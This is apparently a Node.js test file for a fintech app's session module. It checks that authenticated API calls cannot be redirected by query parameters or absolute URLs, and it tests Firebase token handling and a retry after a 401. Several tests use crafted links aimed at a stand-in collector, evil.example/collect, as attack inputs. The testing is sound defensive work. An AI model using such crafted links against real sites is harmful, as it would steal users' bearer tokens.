import test from "node:test";
import assert from "node:assert/strict";
import vm from "node:vm";
import { readFileSync } from "node:fs";

const sessionSource = readFileSync(new URL("../../system/session.js", import.meta.url), "utf8");
const PRODUCTION_API = "https://kingbot-fintech-api-etfv.onrender.com/api";
const FIREBASE_TOKEN = "test-firebase-id-token";

function createHarness(pageUrl, options = {}) {
  const calls = [];
  const location = new URL(pageUrl);
  const browserWindow = {
    location,
    KINGBOT_FIREBASE: {
      getToken: async () => FIREBASE_TOKEN,
      ...(options.firebase || {})
    },
    dispatchEvent() {}
  };
  const document = {
    readyState: "loading",
    addEventListener() {},
    querySelectorAll() { return []; }
  };
  const context = vm.createContext({
    window: browserWindow,
    document,
    URL,
    URLSearchParams,
    Headers,
    fetch: options.fetchImpl || (async (url, options = {}) => {
      calls.push({ url: String(url), options });
      return { ok: true, status: 200, json: async () => ({ ok: true }) };
    }),
    console,
    setTimeout,
    clearTimeout,
    CustomEvent: class CustomEvent {
      constructor(type, init = {}) { this.type = type; this.detail = init.detail; }
    }
  });
  vm.runInContext(sessionSource, context, { filename: "system/session.js" });
  return { api: browserWindow.KINGBOT_API, calls };
}

test("production pages ignore attacker-controlled remote API query parameters", () => {
  const harness = createHarness(
    "https://botking-automation.github.io/KINGBOT-FINETECH/scanner.html?kb-api=https%3A%2F%2Fevil.example%2Fcollect"
  );
  assert.equal(harness.api.baseUrl, PRODUCTION_API);
});

test("production pages cannot switch to the local backend through a crafted link", () => {
  const harness = createHarness(
    "https://botking-automation.github.io/KINGBOT-FINETECH/scanner.html?kb-api=local"
  );
  assert.equal(harness.api.baseUrl, PRODUCTION_API);
});

test("localhost development can explicitly select the local backend", () => {
  const harness = createHarness("http://localhost:5500/scanner.html?kb-api=local");
  assert.equal(harness.api.baseUrl, "http://127.0.0.1:10000/api");
});

test("authenticated requests use the fixed API origin and never the query-string host", async () => {
  const harness = createHarness(
    "https://botking-automation.github.io/KINGBOT-FINETECH/scanner.html?kb-api=https%3A%2F%2Fevil.example"
  );
  await harness.api.request("/auth/session");
  assert.equal(harness.calls.length, 1);
  assert.equal(harness.calls[0].url, PRODUCTION_API + "/auth/session");
  assert.equal(harness.calls[0].options.headers.get("Authorization"), "Bearer " + FIREBASE_TOKEN);
});

test("KINGBOT_API refuses absolute or protocol-relative requests to an external origin", async () => {
  const harness = createHarness("https://botking-automation.github.io/KINGBOT-FINETECH/scanner.html");
  await assert.rejects(
    harness.api.request("https://evil.example/collect"),
    error => error?.message === "KINGBOT_API_ORIGIN_NOT_ALLOWED"
  );
  await assert.rejects(
    harness.api.request("//evil.example/collect"),
    error => error?.message === "KINGBOT_API_ORIGIN_NOT_ALLOWED"
  );
  assert.equal(harness.calls.length, 0, "no authenticated fetch may be sent to an external origin");
});


test("protected API requests wait for Firebase to restore the persisted session", async () => {
  let authReady = false;
  const harness = createHarness(
    "http://127.0.0.1:10000/subscription.html",
    {
      firebase: {
        waitForAuthReady: async () => { authReady = true; },
        getToken: async () => authReady ? FIREBASE_TOKEN : null
      }
    }
  );

  await harness.api.request("/api/subscription/me");

  assert.equal(harness.calls.length, 1);
  assert.equal(
    harness.calls[0].options.headers.get("Authorization"),
    "Bearer " + FIREBASE_TOKEN
  );
});

test("a 401 is retried once with a refreshed token even when the initial token was absent", async () => {
  const calls = [];
  const harness = createHarness(
    "http://127.0.0.1:10000/subscription.html",
    {
      firebase: {
        waitForAuthReady: async () => {},
        getToken: async force => force ? FIREBASE_TOKEN : null
      },
      fetchImpl: async (url, options = {}) => {
        calls.push({ url: String(url), options });
        if (calls.length === 1) {
          return { ok: false, status: 401, json: async () => ({ ok: false }) };
        }
        return { ok: true, status: 200, json: async () => ({ ok: true }) };
      }
    }
  );

  const response = await harness.api.request("/api/subscription/me");

  assert.equal(response.status, 200);
  assert.equal(calls.length, 2);
  assert.equal(calls[0].options.headers.get("Authorization"), null);
  assert.equal(
    calls[1].options.headers.get("Authorization"),
    "Bearer " + FIREBASE_TOKEN
  );
});
